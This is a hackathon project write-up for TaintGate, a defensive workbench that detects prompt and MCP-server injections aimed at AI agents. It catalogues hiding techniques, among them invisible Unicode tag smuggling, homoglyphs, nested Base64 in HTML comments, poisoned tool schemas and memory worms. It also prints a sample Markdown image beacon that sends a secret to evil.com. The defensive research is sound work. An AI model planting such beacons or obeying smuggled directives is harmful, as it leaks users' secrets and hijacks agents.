# Devpost Submission Copy — TaintGate v1.1 (GenHacks 2026)

- **Project Name**: `TaintGate`
- **Elevator Pitch / Tagline**: `Information-flow security workbench, live Gemini function-calling duel & guardrail compiler for AI agents — stop invisible prompt & MCP injections.`
- **Track**: `AI, Agentic Systems, Cybersecurity, and Dev Tools`
- **Try it out links**:
  - Live Demo: `https://taintgate-genhacks-2026.vercel.app`
  - GitHub Repository: `https://github.com/eiekfw/taintgate-genhacks-2026`
- **Video Demo Link**: `https://youtu.be/tUwS97rF230`
- **Built With Tags**: `react`, `typescript`, `vite`, `tailwindcss`, `vitest`, `vercel`, `gemini-api`, `mcp`, `owasp`, `cybersecurity`

---

## About the Project (Markdown Story for Devpost — v1.1)

### Inspiration
Autonomous AI agents are rapidly gaining access to live tools—reviewing GitHub pull requests, calling third-party **Model Context Protocol (MCP)** servers, triaging executive emails, and issuing customer refunds. Yet almost every production agent shares a fundamental architectural flaw: **trusted developer instructions and untrusted external data share the exact same token stream**.

A single hidden directive inside an external PR comment, third-party MCP `tools/list` schema, vendor invoice, or shared agent memory note—especially when concealed with invisible **Unicode Tag Block ASCII smuggling (`U+E0000–U+E007F`)**, recursive Base64-inside-HTML comments, JSON `\uXXXX` escapes, or zero-click Markdown image beacons—can hijack an autonomous agent into exfiltrating secrets or executing destructive actions. Most prompt-security demos are opaque black-box classifiers that require paid API keys just to try. We built **TaintGate** to turn agentic security into an interactive, transparent **information-flow forensics workbench, live LLM duel arena, and production guardrail compiler**.

### What it does
**TaintGate** combines a deterministic 6-layer information-flow firewall with a live server-backed **Gemini 3.8 Flash Function-Calling Duel** on Vercel:

- **Live Gemini 3.8 Flash Function-Calling Duel (`/api/live-duel`)**: With zero API key setup for reviewers, send any untrusted payload to a real `gemini-3.8-flash` model via Vercel Fluid Compute with live `functionDeclarations`, inspect the raw JSON `functionCall` emitted by the LLM, and watch TaintGate's 6-layer deterministic firewall evaluate it in real time.
- **Recursive Multi-Layer De-Obfuscation & Byte-Level Unicode X-Ray**: Unpacks 9 evasion vectors up to recursion depth 3—invisible Unicode Tag ASCII smuggling (`U+E0000–U+E007F`), zero-width character hiding, BiDi Trojan-Source overrides, Cyrillic/Greek confusable homoglyphs, HTML/Markdown comments, zero-click Markdown image exfiltration beacons (`![x](https://evil.com/?secret=...)`), JSON `\uXXXX` escapes, and nested Base64/Hex/URL payloads—plus an interactive **Craft Invisible Attack** encoder.
- **5 Realistic Enterprise Scenarios (Including MCP Tool-Description Poisoning & Cross-Agent Memory Worms)**:
  1. *PR Security Reviewer* (invisible Unicode Tag smuggling inside a code comment)
  2. *MCP Server Auditor* (third-party MCP `tools/list` Rug-Pull nested Base64 schema + **Cross-Agent Shared Memory Worm** propagating `SHARED_MEMORY` taint from Agent A → Agent B + Markdown zero-click image exfiltration)
  3. *Inbox Copilot* (HTML comment delimiter breakout & invisible Unicode email exfil)
  4. *FinOps Support Agent* (Base64 refund hijack + non-malicious `$650` refund triggering interactive **Human-in-the-Loop** approval)
  5. *SQL Analytics Agent* (warehouse row indirect injection & Cyrillic homoglyph bypass)
- **Drag-and-Drop Real File Scanner**: Drop any `.eml`, `.json` (MCP manifest), `.md`, `.diff`, or `.txt` file directly onto the workbench for instant byte-level X-Ray scanning—or download a real poisoned sample file to inspect in your own editor and drop back in.
- **Interactive Live Information-Flow Taint Graph & Policy-as-Code Studio**: Traces provenance (`TRUSTED_SYSTEM`, `SECRET_VAULT`, `UNTRUSTED_DATA`, `SHARED_MEMORY`) across 7 clickable stages. Toggle any of the 6 defense layers (`TG-001`–`TG-006`), edit egress allowlists, and tune injection or autonomous refund caps while watching live enforcement and compiled `taintgate.policy.yaml` update instantaneously.
- **32-Vector OWASP Agentic & MCP Security Benchmark**: Evaluates **26 real adversarial vectors** across 7 threat categories plus **6 benign controls** (achieving **100% Attack Containment** and **100% Benign Utility / zero false positives** under strict defaults), with one-click sandbox replay on every row and **SARIF 2.1.0** export.
- **Enterprise Guardrail & Compliance Compiler**: Compiles your active policy directly into zero-dependency **TypeScript (MCP / Vercel AI SDK)** middleware, **Python (LangGraph)** decorators, **GitHub Actions CI workflows** (`.github/workflows/taintgate-redteam.yml`), **OASIS SARIF 2.1.0** audit reports, and **Policy YAML**.

### How we built it
- **Frontend & Design System**: **React 19**, **TypeScript 5.8**, **Vite 6**, and **Tailwind CSS v4** with a precision daylight instrumentation aesthetic (`Plus Jakarta Sans` + `JetBrains Mono`), full keyboard accessibility, native `<dialog>`, and responsive desktop/mobile layouts.
- **Serverless Live LLM Route**: **Vercel Fluid Compute Function (`api/live-duel.ts`)** using Web Standard `Request`/`Response` calling Google's **Gemini 3.8 Flash** REST API with structured `functionDeclarations` and `toolConfig.functionCallingConfig.mode = 'ANY'`.
- **Deterministic Engine (`src/engine/`)**: Pure TypeScript recursive de-obfuscator (`deobfuscator.ts`), Canary/regex/Shannon-entropy DLP scanner (`dlpScanner.ts`), 6-layer capability policy engine (`policyEngine.ts`), dual-track & live LLM evaluator (`agentSimulator.ts`), 32-vector OWASP + MCP benchmark (`redTeamSuite.ts`), and 5-format compliance compiler (`codeExporter.ts`).
- **Verification**: Automated **Vitest** test suite (`7/7` passing in ~50 ms), live multi-viewport Chrome QA, and live production deployment on **Vercel**.

### Challenges we ran into
- **Base64 Padding Word Boundaries in Recursive Unpacking**: Our initial regex `\b([A-Za-z0-9+/]{20,}={0,2})\b` missed Base64 strings ending in `=` followed by whitespace or quotes because `=` is not a word character. Switching to character-class lookarounds plus comment-stripping per recursion pass unlocked true depth-3 unpacking across nested HTML+Base64 and MCP schemas.
- **Preventing False Positives on Benign Financial Context**: Scoping Layer 6 HITL financial caps strictly to `write`/`privileged` mutating tools kept benign vendor invoices mentioning `$1,240` at 100% Benign Utility (`6/6`).
- **Tuning Live Gemini 3.8 Flash Thinking Overhead**: Live API testing showed default reasoning tokens slowed tool-call responses and consumed output budget; configuring `thinkingLevel: 'MINIMAL'` with `maxOutputTokens: 1024` produced clean, fast structured `functionCall` responses.

### Accomplishments that we're proud of
- Pairing **deterministic, sub-millisecond information-flow enforcement** with a **live, zero-setup Gemini 3.8 Flash function-calling duel** on Vercel so judges can test real LLM tool calls side-by-side with byte-level taint attribution.
- Achieving **100% Attack Containment (26/26)** and **100% Benign Utility (6/6)** across 32 OWASP & MCP vectors—including recursive encoding, MCP Rug-Pulls, Markdown image beacons, and cross-agent memory worms.
- Shipping a complete developer-to-enterprise pipeline from interactive forensics to one-click TypeScript, Python, GitHub Actions CI, and SARIF 2.1.0 compliance export.

### What we learned
- Relying on LLM refusal willpower alone is probabilistic; combining recursive de-obfuscation with **deterministic provenance boundaries, egress allowlists, Canary DLP, and HITL caps** delivers true defense-in-depth.
- Measuring **Benign Utility** alongside **Attack Containment** is essential so security guardrails never break legitimate workflows in production.

### What's next for TaintGate
- Publishing `@taintgate/mcp-guard` (npm) and `taintgate` (PyPI) middleware packages with OpenTelemetry span export for production observability.
- Adding multi-turn adaptive red-team fuzzing and live GitHub PR bot integration using exported `taintgate.policy.yaml` + SARIF uploads.

### Tools, Libraries & AI Attributions
- **Libraries & Frameworks**: React 19, TypeScript, Vite, Tailwind CSS v4, Lucide React, Vitest.
- **Cloud & AI APIs**: Vercel (hosting + Fluid Compute Serverless Functions), Google Gemini API (`gemini-3.8-flash` live function calling).
- **AI Assistance**: Built with AI-assisted coding and design workflows during the GenHacks 2026 hackathon period, with all security engines, automated tests, live Vercel API calls, browser QA, and demo recordings verified end-to-end.
